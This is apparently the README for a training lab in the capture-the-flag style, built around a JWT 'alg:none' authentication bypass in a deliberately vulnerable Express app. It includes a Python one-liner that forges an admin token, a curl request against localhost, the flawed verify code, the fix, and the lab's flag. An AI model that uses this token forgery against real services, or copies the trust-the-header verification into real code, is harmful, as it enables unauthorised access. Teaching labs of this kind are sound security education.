# JWT alg:none — Easy

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express (custom minimal JWT implementation — no external JWT library, so the vulnerable verify logic is fully visible in `server.js`)
**Difficulty:** Easy — server trusts the token's own `alg` header

## Real-World Context

One of the oldest JWT bugs in existence — and still current. A bug bounty writeup from August 2026 documented `alg:none` still working against a live target, disclosing real business records. This isn't a retired technique.

## Objective

Log in as `jdoe` (role: `user`), then forge a token claiming `role: admin` to access `/admin`.

Flag: `FLAG{jwt_alg_none_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8401
```
Visit: `http://localhost:8401/login` (credentials pre-filled: jdoe / letmein)

## Tools to Use

- **Burp Suite** — the "JWT Editor" extension (BApp Store) can decode, edit, and re-encode JWTs, including switching `alg` to `none` and stripping the signature, all in Repeater.
- **jwt.io** (or `jwt_tool` on Kali) — decode your real token, inspect the header/payload structure.
- **curl** / **Python** — for scripting the forged token once you understand the structure (a JWT is just three base64url segments joined by dots — no special tool is strictly required).

## Hints

1. Log in normally first and look at the token you get back — decode it (base64url, three dot-separated parts: header.payload.signature).
2. The header contains `{"alg":"HS256",...}`. What if you changed that to `{"alg":"none",...}` and removed the signature (but kept the trailing dot)?
3. Also change the payload's `role` from `user` to `admin` while you're at it — remember, without a real signature there's nothing stopping you from changing anything.

## Curl Hints

```bash
# A JWT with alg:none is just: base64url(header) + "." + base64url(payload) + "."
# (trailing dot, empty signature)

python3 -c "
import base64, json
def b64url(d): return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b'=').decode()
print(b64url({'alg':'none','typ':'JWT'}) + '.' + b64url({'username':'jdoe','role':'admin'}) + '.')
"

curl http://localhost:8401/admin -H "Authorization: Bearer <paste the forged token here>"
```

## What's Actually Happening

```js
if (header.alg === 'none') {
  return payload; // 🚨 no signature check at all
}
```
The verification function reads `alg` straight out of the attacker-controlled token header and branches its own trust decision based on it. Real fix: the server — not the token — decides which algorithm(s) are acceptable, and that decision must be hard-coded server-side, never read from the token itself.
